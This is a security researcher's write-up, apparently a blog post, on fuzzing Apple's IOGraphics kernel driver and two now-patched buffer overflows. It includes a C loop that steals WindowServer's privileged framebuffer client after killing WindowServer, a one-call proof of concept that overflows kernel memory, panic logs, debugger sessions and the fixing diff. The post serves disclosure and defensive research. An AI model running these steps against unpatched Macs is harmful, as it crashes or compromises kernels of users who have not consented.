> 本文由 [简悦 SimpRead](http://ksria.com/simpread/) 转码， 原文地址 [jprx.io](https://jprx.io/2026/iographics-fuzzer/)

> Finding bugs in Apple's graphics drivers

[< Home](https://jprx.io/) [Dark Mode](#)

### How I discovered a few kernel bugs in Apple’s graphics driver stack.

[IOGraphicsFamily](https://github.com/apple-oss-distributions/IOGraphics/tree/IOGraphics-600) is the base driver class for many graphics-related IOKit facilities in Darwin. Back in 2024 I implemented a fuzzer for IOGraphics and discovered a couple of vulnerabilities, both fixed in macOS Tahoe 26.4 with [`IOGraphics-600`](https://github.com/apple-oss-distributions/IOGraphics/commit/76285384ff0ce63965a21b8023bf6d7e447fcc19):

*   [CVE-2026-28841](https://support.apple.com/en-us/126794): “A buffer overflow was addressed with improved size validation.”
*   [CVE-2026-28842](https://support.apple.com/en-us/126794): “The issue was addressed with improved bounds checks.”

I decided to fuzz IOGraphics since it is one of the few source-available kexts. And of course, being a kext, IOGraphics runs in kernel mode, making it de facto an interesting target (albeit Intel-only).

The first step in fuzzing something is talking to it. In this case, we want to communicate with the IOGraphics kext from a usermode process. On Darwin, the mechanism for communicating with IOKit drivers is through calling external methods on a user client with [`IOConnectCallMethod`](https://developer.apple.com/documentation/iokit/1514240-ioconnectcallmethod?language=objc), which is essentially the Apple version of `ioctl`:

1.  Use `IOServiceGetMatchingService` to lookup a service in the IOKit registry.
2.  Use `IOServiceOpen` to open a user client for the service.
3.  Use `IOConnectCallMethod` to call external methods on the user client.

I grepped through the IOGraphics source looking for any `IOService`s that expose a user client and discovered [`IOFramebuffer`](https://github.com/apple-oss-distributions/IOGraphics/blob/IOGraphics-600/IOGraphicsFamily/IOFramebuffer.cpp#L3985). It [defines the following methods](https://github.com/apple-oss-distributions/IOGraphics/blob/IOGraphics-600/IOGraphicsFamily/IOFramebufferUserClient.cpp#L316) which are callable from userspace, provided we can obtain an appropriate user client:

<table><colgroup><col> <col> <col> </colgroup><thead><tr><th>Selector</th><th>Name</th><th><code>scalarInput</code>s</th></tr></thead><tbody><tr><td>0</td><td><code>IOFramebuffer::extCreateSharedCursor</code></td><td>3</td></tr><tr><td>1</td><td><code>IOFramebuffer::extGetPixelInformation</code></td><td>3</td></tr><tr><td>2</td><td><code>IOFramebuffer::extGetCurrentDisplayMode</code></td><td>0</td></tr><tr><td>3</td><td><code>IOFramebuffer::extSetStartupDisplayMode</code></td><td>2</td></tr><tr><td>4</td><td><code>IOFramebuffer::extSetDisplayMode</code></td><td>2</td></tr><tr><td>5</td><td><code>IOFramebuffer::extGetInformationForDisplayMode</code></td><td>1</td></tr><tr><td>6</td><td><code>IOFramebuffer::extGetDisplayModeCount</code></td><td>0</td></tr><tr><td>7</td><td><code>IOFramebuffer::extGetDisplayModes</code></td><td>0</td></tr><tr><td>8</td><td><code>IOFramebuffer::extGetVRAMMapOffset</code></td><td>1</td></tr><tr><td>9</td><td><code>IOFramebuffer::extSetBounds</code></td><td>0</td></tr><tr><td>10</td><td><code>IOFramebuffer::extSetNewCursor</code></td><td>3</td></tr><tr><td>11</td><td><code>IOFramebuffer::extSetGammaTable</code></td><td>5</td></tr><tr><td>12</td><td><code>IOFramebuffer::extSetCursorVisible</code></td><td>1</td></tr><tr><td>13</td><td><code>IOFramebuffer::extSetCursorPosition</code></td><td>3</td></tr><tr><td>14</td><td><code>IOFramebuffer::extAcknowledgeNotification</code></td><td><code>kIOUCVariableStructureSize</code></td></tr><tr><td>15</td><td><code>IOFramebuffer::extSetColorConvertTable</code></td><td>1</td></tr><tr><td>16</td><td><code>IOFramebuffer::extSetCLUTWithEntries</code></td><td>2</td></tr><tr><td>17</td><td><code>IOFramebuffer::extValidateDetailedTiming</code></td><td>0</td></tr><tr><td>18</td><td><code>IOFramebuffer::extGetAttribute</code></td><td>1</td></tr><tr><td>19</td><td><code>IOFramebuffer::extSetAttribute</code></td><td>2</td></tr><tr><td>20</td><td><code>IOFramebuffer::extSetHibernateGammaTable</code></td><td>3</td></tr></tbody></table>

Reading through [`IOFramebuffer::newUserClient`](https://github.com/apple-oss-distributions/IOGraphics/blob/IOGraphics-600/IOGraphicsFamily/IOFramebuffer.cpp#L4010), we can see that there are two kinds of user clients: `kIOFBServerConnectType` (0) and `kIOFBSharedConnectType` (1):

```
IOReturn IOFramebuffer::newUserClient(  task_t          owningTask,
                                        void *          security_id,
                                        UInt32          type,
                                        IOUserClient ** clientH )
{
    ...
    switch (type) {
        case kIOFBServerConnectType: // 0
            if (fServerConnect)
                err = kIOReturnExclusiveAccess; // only allow one client at a time
            else
                ...
                newConnect = IOFramebufferUserClient::withTask(owningTask);
                ...
            break;

        case kIOFBSharedConnectType: // 1
            ...

        default:
            err = kIOReturnBadArgument;
    }

```

Only one server connection can exist at a time, but many shared connections can exist. Let’s ignore the shared clients for now since they aren’t super interesting. I’ll call the server connection a “type 0” user client. Many of the more interesting external methods are only accessible to the type 0 server connection, so I wanted to fuzz those.

With `ioreg` I could see both user client types are present:

```
+-o .Display_boot  <class IONDRVFramebuffer, id 0x1000002f9, registered, matched, active, busy 0 (62 ms), retain 20>
  +-o IOFramebufferSharedUserClient  <class IOFramebufferSharedUserClient, id 0x10000046c, !registered, !matched, active, busy 0, retain 4>
  +-o IOFramebufferUserClient  <class IOFramebufferUserClient, id 0x1000006e6, !registered, !matched, active, busy 0, retain 5>

```

`IOFramebuffer::newUserClient` ensures only one type 0 user client can exist at a time via the `fServerConnect` member variable. If a second process tries to open another user client, you’ll just get `kIOReturnExclusiveAccess` instead.

I naively tried to open a type 0 user client connection and, as you may have expected, was denied, as something else in the system already owns it. I wondered: can I just **kill whatever process already owned the client** and take it for myself?

In [`IOFramebuffer::close`](https://github.com/apple-oss-distributions/IOGraphics/blob/IOGraphics-600/IOGraphicsFamily/IOFramebuffer.cpp#L10385), when the user client connection terminates, `fServerConnect` is reset to null, meaning the user client is up for grabs for whoever asks for it next:

```
void IOFramebuffer::close( void ) {
    ...
    fServerConnect = NULL;
    ...
}

```

As you’ll recall from `IOFramebuffer::newUserClient`, IOGraphics never checks who tried to open the user client (eg. for a specific entitlement or something), just that only one process owns it at a time. If I could get the current server connection to call `IOFramebuffer::close`, I could race it to reopen the user client and effectively steal it for myself.

In the code for `IOFramebuffer` I saw numerous references to the `WindowServer` process, so I figured there was a good chance that `WindowServer` was what held the server user client. That would make sense, as `WindowServer` is literally the server in charge of orchestrating graphics.

I setup an infinite loop that constantly tried to open the type 0 user client for `IOFramebuffer`, and in another window, tried killing `WindowServer` with `sudo killall -9 WindowServer` (we’ll see other ways to kill the window server without root later):

```
#include <stdio.h>
#include <IOKit/IOKitLib.h>
#include <IOKit/graphics/IOGraphicsLib.h>

int main() {
  kern_return_t krv;
  io_service_t srv;
  io_connect_t uc;

  srv = IOServiceGetMatchingService(kIOMainPortDefault, IOServiceMatching("IOFramebuffer"));
  do {
    krv = IOServiceOpen(srv, mach_task_self(), kIOFBServerConnectType, &uc);
  } while(KERN_SUCCESS != krv);

  printf("got client!\n");
}

```

Sure enough, once `WindowServer` was dead, two things happened:

1.  The screen went completely black except for a cursor in the top left.
2.  My process obtained a type 0 user client.

We stole the user client from `WindowServer`!

![](https://jprx.io/2026/iographics-fuzzer/meme1.png)

Now that we have a type 0 user client, we’ve effectively taken the role of the window server, and can call obscure kernel methods in IOGraphics that normally only the window server can.

I read through the source of `IOFramebuffer` and its various external methods and implemented code to call each external method with “reasonable” arguments. At minimum, we need to get the number of arguments right, as otherwise the external method calls will get rejected before even touching kext code.

I also tried to format the arguments using reasonable but slightly off values. For example, [`IOFramebuffer::createSharedCursor`](https://github.com/apple-oss-distributions/IOGraphics/blob/IOGraphics-600/IOGraphicsFamily/IOFramebuffer.cpp#L3746) starts off by checking arguments:

```
IOReturn IOFramebuffer::createSharedCursor(
    int cursorversion, int maxWidth, int maxWaitWidth )
{
    ...
    shmemVersion = cursorversion & kIOFBShmemVersionMask;

    ...
    if (uMaxWidth > kIOFBMaxCursorWidth || uMaxWaitWidth > kIOFBMaxCursorWidth)
        return (kIOReturnNoMemory);

    if (uMaxWidth == 0 || uMaxWaitWidth == 0)
        return (kIOReturnBadArgument);

    if (shmemVersion == kIOFBTenPtTwoShmemVersion) {
        numCursorFrames = (kIOFBShmemCursorNumFramesMask & cursorversion)
                          >> kIOFBShmemCursorNumFramesShift;
        if (numCursorFrames > kIOFBMaxCursorFrames)
            return (kIOReturnNoMemory);

        if (0 == numCursorFrames)
            return (kIOReturnBadArgument);

        ...
    }
    else if (shmemVersion == kIOFBTenPtOneShmemVersion) {
        ...
    }
    else {
        ...
        return (kIOReturnUnsupported);
    }


```

To explore the actually interesting behavior deeper in the function, our fuzzer should ensure that all arguments at least pass these basic checks. For the case of `cursorversion`, IOGraphics expects a well-defined tagged union (hilariously with the last update being for OS X 10.2, released in 2002):

```
enum {
    // version for IOFBCreateSharedCursor
    kIOFBShmemVersionMask       = 0x000000ff,
    kIOFBTenPtOneShmemVersion   = 2,
    kIOFBTenPtTwoShmemVersion   = 3,
    kIOFBCurrentShmemVersion    = 2,

    // number of frames in animating cursor (if > kIOFBTenPtTwoShmemVersion)
    kIOFBShmemCursorNumFramesMask       = 0x00ff0000,
    kIOFBShmemCursorNumFramesShift      = 16,
};

//
// Cursor and Window Server state data, occupying a slice of shared memory
// between the kernel and WindowServer.
//
/*! @enum CursorParameters
    @constant kIOFBNumCursorFrames The number of cursor images stored in the StdFBShmem_t structure.
    @constant kIOFBNumCursorFramesShift Used with waiting cursors.
    @constant kIOFBMaxCursorDepth The maximum cursor pixel depth.
*/
enum {
#if IOFB_ARBITRARY_FRAMES_CURSOR
    kIOFBMainCursorIndex        = 0,
    kIOFBWaitCursorIndex        = 1,
    kIOFBNumCursorIndex         = 4,
#else
    kIOFBNumCursorFrames        = 4,
    kIOFBNumCursorFramesShift   = 2,
#endif
    kIOFBMaxCursorDepth         = 32,
    kIOFBMaxCursorWidth         = 256,
    kIOFBMaxCursorFrames        = 32,
};

```

The width and height should also be between 0 and 256. Our fuzzer should make sure what we pass to IOGraphics at least passes these checks. (this is why having source is nice).

I wrote a fuzzer that:

1.  Kills the window server and steals the `IOFramebuffer` user client.
2.  Spawns a few threads that each randomly call `IOFramebuffer` external methods with valid but random inputs.

I setup a fleet of `x86_64` virtual machines running macOS each configured to boot the machine, launch the fuzzer, and log any kernel panics. The VMs were running in Qemu via [OSX-KVM](https://github.com/kholia/osx-kvm).

I used `x86_64` virtual machines running in Qemu because the infrastructure on Qemu was way better than Apple’s Virtualization framework. With Qemu, it’s easy to run many VMs from a single snapshot, collect panic logs from the serial port, and otherwise orchestrate the fuzzing process. Not to mention that Apple Silicon devices get `IOMobileFramebufferUserClient` instead of `IOFramebufferUserClient`, the driver we’re trying to fuzz.

Almost immediately kernel panics started happening, even without coverage or any feedback at all.

The first kernel panic I observed was a page fault in [`IOFramebuffer::createSharedCursor`](https://github.com/apple-oss-distributions/IOGraphics/blob/IOGraphics-599/IOGraphicsFamily/IOFramebuffer.cpp#L3746):

```
Debugger: Unexpected kernel trap number: 0xe, RIP: 0xffffff800c701106, CR2: 0xffffffcb8c585000
CPU 7 panic trap number 0xe, rip 0xffffff800c701106
cr0 0x000000008001003b cr2 0xffffffcb8c585000 cr3 0x00000000501020cf cr4 0x00000000001606e0
Debugger called: <panic>
panic(cpu 7 caller 0xffffff800cb496be): Kernel trap at 0xffffff800c701106, type 14=page fault, registers:
CR0: 0x000000008001003b, CR2: 0xffffffcb8c585000, CR3: 0x00000000501020cf, CR4: 0x00000000001606e0
RAX: 0x0000000000000000, RBX: 0xffffffaf13162900, RCX: 0x000000000007f0f0, RDX: 0x0000000000080000
RSP: 0xffffffba532db978, RBP: 0xffffffba532db9c0, RSI: 0x00000000008400f0, RDI: 0xffffffcb8c585000
R8:  0x00000000001f5004, R9:  0xffffff9a468a0380, R10: 0x0000000000005000, R11: 0x0000000000000100
R12: 0x0000000000000020, R13: 0xffffffcb8bdc4000, R14: 0x0000000000000100, R15: 0x0000000000000100
RFL: 0x0000000000010246, RIP: 0xffffff800c701106, CS:  0x0000000000000008, SS:  0x0000000000000010
Fault CR2: 0xffffffcb8c585000, Error code: 0x0000000000000002, Fault CPU: 0x7 VMM, PL: 0, VF: 1

Panicked task 0xffffffaa45c0b698: 1 threads: pid 696: poc
Backtrace (CPU 7), panicked thread: 0xffffffa0ade71598, Frame : Return Address
0xffffffba532db250 : 0xffffff800c9ecc41 mach_kernel : _handle_debugger_trap + 0x4c1
0xffffffba532db2a0 : 0xffffff800cb598ec mach_kernel : _kdp_i386_trap + 0x11c
0xffffffba532db2e0 : 0xffffff800cb48f6b mach_kernel : _kernel_trap + 0x48b
0xffffffba532db3a0 : 0xffffff800c982971 mach_kernel : _return_from_trap + 0xc1
0xffffffba532db3c0 : 0xffffff800c9ecf37 mach_kernel : _DebuggerTrapWithState + 0x67
0xffffffba532db4c0 : 0xffffff800c9ec5d2 mach_kernel : _panic_trap_to_debugger + 0x1e2
0xffffffba532db530 : 0xffffff800d1d4938 mach_kernel : _panic + 0x81
0xffffffba532db620 : 0xffffff800cb496be mach_kernel : _sync_iss_to_iks + 0x2ae
0xffffffba532db7a0 : 0xffffff800cb493bd mach_kernel : _kernel_trap + 0x8dd
0xffffffba532db860 : 0xffffff800c982971 mach_kernel : _return_from_trap + 0xc1
0xffffffba532db880 : 0xffffff800c701106
0xffffffba532db9c0 : 0xffffff7fa1cc9db4 com.apple.iokit.IOGraphicsFamily : IOFramebuffer::extCreateSharedCursor(OSObject*, void*, IOExternalMethodArguments*) + 0x4a
0xffffffba532db9f0 : 0xffffff7fa1ce0fdf com.apple.iokit.IOGraphicsFamily : IOFramebufferUserClient::externalMethod(unsigned int, IOExternalMethodArguments*, IOExternalMethodDispatch*, OSObject*, void*) + 0x85
0xffffffba532dba40 : 0xffffff800d13a8d6 mach_kernel : IOUserClient::callExternalMethod(unsigned int, IOExternalMethodArguments*) + 0x86
0xffffffba532dba70 : 0xffffff800d13ac4d mach_kernel : _is_io_connect_method + 0x31d
0xffffffba532dbbe0 : 0xffffff800cb0086f mach_kernel : _iokit_server_routine + 0x3c2f
0xffffffba532dbd00 : 0xffffff800c9c9e90 mach_kernel : _ipc_kmsg_send + 0x710
0xffffffba532dbda0 : 0xffffff800c9dd335 mach_kernel : _mach_msg_overwrite_trap + 0x5a5
0xffffffba532dbdf0 : 0xffffff800c9dda24 mach_kernel : _mach_msg2_trap + 0x444
0xffffffba532dbee0 : 0xffffff800cb2db0a mach_kernel : _mach_call_munger64 + 0x23a
0xffffffba532dbfa0 : 0xffffff800c982dd6 mach_kernel : _hndl_mach_scall64 + 0x16
      Kernel Extensions in backtrace:
         com.apple.iokit.IOGraphicsFamily(598.0)[BEA504A3-650F-3015-99A5-D8E1801AE95D]@0xffffff7fa1cbc000->0xffffff7fa1ceafff
            dependency: com.apple.iokit.IOPCIFamily(2.9)[7EAD85CE-638E-3217-A14D-09DF66BA8265]@0xffffff800edfa000->0xffffff800ee2cfff


```

Looking through `IOFramebuffer::createSharedCursor` in `IOGraphics-599` (the last version before the fix) at line [3824](https://github.com/apple-oss-distributions/IOGraphics/blob/IOGraphics-599/IOGraphicsFamily/IOFramebuffer.cpp#L3824), we can see what’s happening:

```
// 1. size is calculated based on attacker arguments
size = sizeof( StdFBShmem_t)
           + maxImageSize
           + max(maxImageSize, maxWaitImageSize)
           + ((numCursorFrames - 1) * maxWaitImageSize);

// 2. if sharedCursor doesn't exist, allocate it.
// otherwise, wrongly assume existing sharedCursor is big enough.
if (!sharedCursor)
{
    priv = NULL;
    sharedCursor = IOBufferMemoryDescriptor::withOptions(
            kIODirectionNone | kIOMemoryKernelUserShared, size );
    ...
}

shmem = (StdFBShmem_t *) sharedCursor->getBytesNoCopy();
...

// 3. assume sharedCursor is large enough for `size` bytes.
// if size is larger than sharedCursor, a buffer overflow is triggered.
bzero( shmem, size );

```

1.  In step 1, `maxImageSize`, `maxWaitImageSize`, and `numCursorFrames` are all attacker-controlled inputs.
    
2.  In step 2, If `sharedCursor` is NULL, a new `IOBufferMemoryDescriptor` is created of size `size`. The bug happens when `sharedCursor` already exists. In that case, no length check is performed against the existing buffer- `sharedCursor` is assumed to be large enough for the value of `size` we just calculated based on user input.
    
3.  In step 3, `size` bytes are written into `sharedCursor` via `bzero`. A buffer overflow occurs during `bzero` if `size` is larger than `sharedCursor`’s capacity.
    

When our fuzzer runs, `WindowServer` already setup a shared cursor. Using a kernel debugger we can observe exactly how `WindowServer` configures the shared cursor:

```
Process 1 stopped
* thread #19, name = '0xffffffa0ad9610c8', queue = 'cpu-2', stop reason = breakpoint 2.1
    frame #0: 0xffffff7fa1cca213 IOGraphicsFamily`IOFramebuffer::createSharedCursor(this=0xffffffaf13162900, cursorversion=<unavailable>, maxWidth=256, maxWaitWidth=256) at IOFramebuffer.cpp:3908:10 [opt]
Target 0: (kernel) stopped.

(lldb) p/x size
(size_t) 0x00000000007c00f0

(lldb) p/x *this->sharedCursor
(IOBufferMemoryDescriptor) {
  ...
  _buffer = 0xffffffcb8bdc4000
  _capacity = 0x00000000007c00f0
  ...
}

```

`WindowServer` defaults to a shared cursor of `0x7c00f0` bytes. Since we assume the `WindowServer` ran before us, the shared cursor will already be allocated at that size. By manipulating the arguments to `createSharedCursor` we can get `size` to be as large as `0x8400f0`.

(Note that even when we kill the window server, IOGraphics doesn’t reset the shared cursor: it remains allocated at its previous size even if the process connected to the user client changes).

If we steal the user client and call `createSharedCursor` ourselves while maximizing the size variable, we end up here:

```
* thread #27, name = '0xffffffa0ade71598', queue = 'cpu-5', stop reason = breakpoint 2.1
    frame #0: 0xffffff7fa1cca213 IOGraphicsFamily`IOFramebuffer::createSharedCursor(this=0xffffffaf13162900, cursorversion=<unavailable>, maxWidth=256, maxWaitWidth=256) at IOFramebuffer.cpp:3908:10 [opt]
Target 0: (kernel) stopped.

(lldb) p/x *this->sharedCursor
(IOBufferMemoryDescriptor) {
  ...
  _buffer = 0xffffffcb8bdc4000
  _capacity = 0x00000000007c00f0
  ...
}

(lldb) p/x size
(size_t) 0x00000000008400f0

```

We can see that the `sharedCursor` allocated by `WindowServer` is still hanging around and is still `0x7c00f0` bytes large. However, we set `size` to `0x8400f0`. If we keep going just a bit further, we’ll call `bzero` like this:

```
bzero( shmem, size );

```

Checking back in the kernel debugger, we see we’ve crashed!

```
(lldb) c
Process 1 resuming
Process 1 stopped
* thread #27, name = '0xffffffa0ade71598', queue = 'cpu-5', stop reason = breakpoint 1.1
    frame #0: 0xffffff800d1d4915 kernel`panic(str="Kernel trap at 0x%016llx, type %d=%s, registers:\nCR0: 0x%016llx, CR2: 0x%016llx, CR3: 0x%016llx, CR4: 0x%016llx\nRAX: 0x%016llx, RBX: 0x%016llx, RCX: 0x%016llx, RDX: 0x%016llx\nRSP: 0x%016llx, RBP: 0x%016llx, RSI: 0x%016llx, RDI: 0x%016llx\nR8:  0x%016llx, R9:  0x%016llx, R10: 0x%016llx, R11: 0x%016llx\nR12: 0x%016llx, R13: 0x%016llx, R14: 0x%016llx, R15: 0x%016llx\nRFL: 0x%016llx, RIP: 0x%016llx, CS:  0x%016llx, SS:  0x%016llx\nFault CR2: 0x%016llx, Error code: 0x%016llx, Fault CPU: 0x%x%s%s%s%s, PL: %d, VF: %d\n") at debug.c:1116:2 [opt]
Target 0: (kernel) stopped.
(lldb) bt
* thread #27, name = '0xffffffa0ade71598', queue = 'cpu-5', stop reason = breakpoint 1.1
  * frame #0: 0xffffff800d1d4915 kernel`panic(str="Kernel trap at 0x%016llx, type %d=%s, registers:\nCR0: 0x%016llx, CR2: 0x%016llx, CR3: 0x%016llx, CR4: 0x%016llx\nRAX: 0x%016llx, RBX: 0x%016llx, RCX: 0x%016llx, RDX: 0x%016llx\nRSP: 0x%016llx, RBP: 0x%016llx, RSI: 0x%016llx, RDI: 0x%016llx\nR8:  0x%016llx, R9:  0x%016llx, R10: 0x%016llx, R11: 0x%016llx\nR12: 0x%016llx, R13: 0x%016llx, R14: 0x%016llx, R15: 0x%016llx\nRFL: 0x%016llx, RIP: 0x%016llx, CS:  0x%016llx, SS:  0x%016llx\nFault CR2: 0x%016llx, Error code: 0x%016llx, Fault CPU: 0x%x%s%s%s%s, PL: %d, VF: %d\n") at debug.c:1116:2 [opt]
    frame #1: 0xffffff800cb496be kernel`panic_trap(regs=0xffffffba532db8a0, trapname=<unavailable>, pl=<unavailable>, fault_result=<unavailable>) at trap.c:962:2 [opt]
    frame #2: 0xffffff800cb493bd kernel`kernel_trap(state=<unavailable>, lo_spp=<unavailable>) at trap.c:906:2 [opt]
    frame #3: 0xffffff800c982971 kernel`trap_from_kernel + 38
    frame #4: 0xffffff800c701106 kernel`__bzero + 6
    frame #5: 0xffffff7fa1cca226 IOGraphicsFamily`IOFramebuffer::createSharedCursor(int, int, int) [inlined] bzero(s=0xffffffcb8bdc4000, (null)=18446744073709551615, n=8650992) at string.h:353:2 [opt]
    frame #6: 0xffffff7fa1cca21a IOGraphicsFamily`IOFramebuffer::createSharedCursor(this=0xffffffaf13162900, cursorversion=<unavailable>, maxWidth=256, maxWaitWidth=256) at IOFramebuffer.cpp:3911:5 [opt]
    frame #7: 0xffffff7fa1cc9db4 IOGraphicsFamily`IOFramebuffer::extCreateSharedCursor(target=0xffffffaf13162900, reference=<unavailable>, args=<unavailable>) at IOFramebuffer.cpp:2623:14 [opt]
    frame #8: 0xffffff7fa1ce0fdf IOGraphicsFamily`IOFramebufferUserClient::externalMethod(this=0xffffffa5797a3900, selector=0, args=0xffffffba532dba88, dispatch=<unavailable>, target=<unavailable>, reference=<unavailable>) at IOFramebufferUserClient.cpp:372:18 [opt]
    frame #9: 0xffffff800d13a8d6 kernel`IOUserClient::callExternalMethod(this=0xffffffa5797a3900, selector=0, args=0xffffffba532dba88) at IOUserClient.cpp:6440:9 [opt]
    frame #10: 0xffffff800d13ac4d kernel`is_io_connect_method(connection=<unavailable>, selector=<unavailable>, scalar_input=<unavailable>, scalar_inputCnt=<unavailable>, inband_input=<unavailable>, inband_inputCnt=<unavailable>, ool_input=0, ool_input_size=0, inband_output="", inband_outputCnt=0xffffffba4528580c, scalar_output=0xffffffba532dbc50, scalar_outputCnt=0xffffffba532dbc4c, ool_output=0, ool_output_size=0xffffffa0adc945ac) at IOUserClient.cpp:5082:17 [opt]
    frame #11: 0xffffff800cb0086f kernel`_Xio_connect_method(InHeadP=<unavailable>, InDataP=<unavailable>, InTrailerP=<unavailable>, OutHeadP=0xffffffa0ae44df40, OutDataP=0xffffffba45285800) at device_server.c:9172:19 [opt]
    frame #12: 0xffffff800c9c9e90 kernel`ipc_kmsg_send [inlined] ipc_kobject_server_internal(port=<unavailable>, request=0xffffffa0adc94500, replyp=0xffffffba532dbd50) at ipc_kobject.c:608:2 [opt]
    frame #13: 0xffffff800c9c9b08 kernel`ipc_kmsg_send [inlined] ipc_kobject_server(port=<unavailable>, request=0xffffffa0adc94500, option=MACH64_SEND_MSG | MACH64_RCV_MSG | MACH64_SEND_KOBJECT_CALL | MACH64_POLICY_DEFAULT | MACH64_MACH_MSG2) at ipc_kobject.c:689:8 [opt]
    frame #14: 0xffffff800c9c99bc kernel`ipc_kmsg_send(kmsg=0xffffffa0adc94500, options=<unavailable>, send_timeout=0) at ipc_kmsg.c:5341:10 [opt]
    frame #15: 0xffffff800c9dd335 kernel`mach_msg_trap_send(send_uctx=0xffffffba532dbe60, options=MACH64_SEND_MSG | MACH64_RCV_MSG | MACH64_SEND_KOBJECT_CALL | MACH64_POLICY_DEFAULT | MACH64_MACH_MSG2, msg_timeout=0, priority=<unavailable>) at mach_msg.c:731:7 [opt]
    frame #16: 0xffffff800c9dda24 kernel`mach_msg2_trap(args=0xffffffba532dbf00) at mach_msg.c:1010:8 [opt]
    frame #17: 0xffffff800cb2db0a kernel`mach_call_munger64(state=0xffffffa579534de0) at bsd_i386.c:708:11 [opt]
    frame #18: 0xffffff800c982dd6 kernel`hndl_mach_scall64 + 22

(lldb) register read cr2
     cr2 = 0xffffffcb8c585000

```

CR2 shows we faulted writing to `0xffffffcb8c585000`, which is `0x7C1000` bytes after the start of sharedCursor (`0xffffffcb8bdc4000`). As sharedCursor has capacity `0x07c00f0`, we overflowed past the end of sharedCursor and into the next page, which was not mapped in this case, so we got a page fault.

PoC
---

Just one external method call is all you need:

```
IOConnectCallMethod(
    conn, IOFramebufferCreateSharedCursor,
    (const uint64_t[]){
        // Maximize `size` in createSharedCursor by setting all fields to their max value:
        kIOFBTenPtTwoShmemVersion | (kIOFBMaxCursorFrames << kIOFBShmemCursorNumFramesShift),
        kIOFBMaxCursorWidth,
        kIOFBMaxCursorWidth
    }, 3,
    NULL, 0, NULL, 0, NULL, 0
);

```

Origin of the Bug
-----------------

This bug has existed in macOS since October 2019. macOS Catalina 10.15 introduced this bug with `IOGraphics-558.3.1`, where the `sharedCursor` length check was removed. Here is the relevant patch that introduced the bug:

```
-    if (!sharedCursor || (size != sharedCursor->getLength()))
+    if (!sharedCursor)
     {
-        IOBufferMemoryDescriptor * newDesc;
-
-        priv = 0;
-        newDesc = IOBufferMemoryDescriptor::withOptions(
-                      kIODirectionNone | kIOMemoryKernelUserShared, size );
-        if (!newDesc)
+        priv = NULL;
+        sharedCursor = IOBufferMemoryDescriptor::withOptions(
+                kIODirectionNone | kIOMemoryKernelUserShared, size );
+        if (!sharedCursor)
         {
             IOFB_END(createSharedCursor,kIOReturnNoMemory,__LINE__,0);
             return (kIOReturnNoMemory);
         }
-
-        if (sharedCursor)
-            sharedCursor->release();
-        sharedCursor = newDesc;


```

Previously, `sharedCursor` would be reallocated if the size did not match. However, after this commit, no such check occurs.

Fix
---

This was fixed in [`IOGraphics-600`](https://github.com/apple-oss-distributions/IOGraphics/commit/76285384ff0ce63965a21b8023bf6d7e447fcc19), which now releases sharedCursor and reallocates it if the size doesn’t match:

```
@@ -3826,6 +3829,11 @@ IOReturn IOFramebuffer::createSharedCursor(
            + max(maxImageSize, maxWaitImageSize)
            + ((numCursorFrames - 1) * maxWaitImageSize);

+    if (sharedCursor && sharedCursor->getLength() != size) {
+        OSSafeReleaseNULL(sharedCursor);
+        sharedCursor = NULL;
+    }
+
     if (!sharedCursor)
     {
         priv = NULL;


```

Surprise, it’s another crash in `createSharedCursor` at the exact same `bzero` call!

```
Debugger called: <panic>
panic(cpu 1 caller 0xffffff80117496be): Kernel trap at 0xffffff8011301106, type 14=page fault, registers:
CR0: 0x000000008001003b, CR2: 0xffffffd574de5000, CR3: 0x000000022593f18a, CR4: 0x00000000001606e0
RAX: 0x0000000000000000, RBX: 0xffffffa3c66d6700, RCX: 0x00000003ff83f0f4, RDX: 0x0000000000000008
RSP: 0xffffffb47ac6f978, RBP: 0xffffffb47ac6f9c0, RSI: 0x00000004000000f4, RDI: 0xffffffd574de5000
R8:  0xffffff803debb680, R9:  0xffffff8a2e0ea380, R10: 0x0000000000001000, R11: 0x0000000000000010
R12: 0x0000000000000000, R13: 0xffffffd574624000, R14: 0x0000000000000001, R15: 0x0000000000000001
RFL: 0x0000000000010246, RIP: 0xffffff8011301106, CS:  0x0000000000000008, SS:  0x0000000000000010
Fault CR2: 0xffffffd574de5000, Error code: 0x0000000000000002, Fault CPU: 0x1 VMM, PL: 0, VF: 1

Panicked task 0xffffff9a2c69b2e8: 1 threads: pid 589: poc
Backtrace (CPU 1), panicked thread: 0xffffff9efc096b30, Frame : Return Address
0xffffffb47ac6f250 : 0xffffff80115ecc41 mach_kernel : _handle_debugger_trap + 0x4c1
0xffffffb47ac6f2a0 : 0xffffff80117598ec mach_kernel : _kdp_i386_trap + 0x11c
0xffffffb47ac6f2e0 : 0xffffff8011748f6b mach_kernel : _kernel_trap + 0x48b
0xffffffb47ac6f3a0 : 0xffffff8011582971 mach_kernel : _return_from_trap + 0xc1
0xffffffb47ac6f3c0 : 0xffffff80115ecf37 mach_kernel : _DebuggerTrapWithState + 0x67
0xffffffb47ac6f4c0 : 0xffffff80115ec5d2 mach_kernel : _panic_trap_to_debugger + 0x1e2
0xffffffb47ac6f530 : 0xffffff8011dd4938 mach_kernel : _panic + 0x81
0xffffffb47ac6f620 : 0xffffff80117496be mach_kernel : _sync_iss_to_iks + 0x2ae
0xffffffb47ac6f7a0 : 0xffffff80117493bd mach_kernel : _kernel_trap + 0x8dd
0xffffffb47ac6f860 : 0xffffff8011582971 mach_kernel : _return_from_trap + 0xc1
0xffffffb47ac6f880 : 0xffffff8011301106
0xffffffb47ac6f9c0 : 0xffffff7fa68c9db4 com.apple.iokit.IOGraphicsFamily : IOFramebuffer::extCreateSharedCursor(OSObject*, void*, IOExternalMethodArguments*) + 0x4a
0xffffffb47ac6f9f0 : 0xffffff7fa68e0fdf com.apple.iokit.IOGraphicsFamily : IOFramebufferUserClient::externalMethod(unsigned int, IOExternalMethodArguments*, IOExternalMethodDispatch*, OSObject*, void*) + 0x85
0xffffffb47ac6fa40 : 0xffffff8011d3a8d6 mach_kernel : IOUserClient::callExternalMethod(unsigned int, IOExternalMethodArguments*) + 0x86
0xffffffb47ac6fa70 : 0xffffff8011d3ac4d mach_kernel : _is_io_connect_method + 0x31d
0xffffffb47ac6fbe0 : 0xffffff801170086f mach_kernel : _iokit_server_routine + 0x3c2f
0xffffffb47ac6fd00 : 0xffffff80115c9e90 mach_kernel : _ipc_kmsg_send + 0x710
0xffffffb47ac6fda0 : 0xffffff80115dd335 mach_kernel : _mach_msg_overwrite_trap + 0x5a5
0xffffffb47ac6fdf0 : 0xffffff80115dda24 mach_kernel : _mach_msg2_trap + 0x444
0xffffffb47ac6fee0 : 0xffffff801172db0a mach_kernel : _mach_call_munger64 + 0x23a
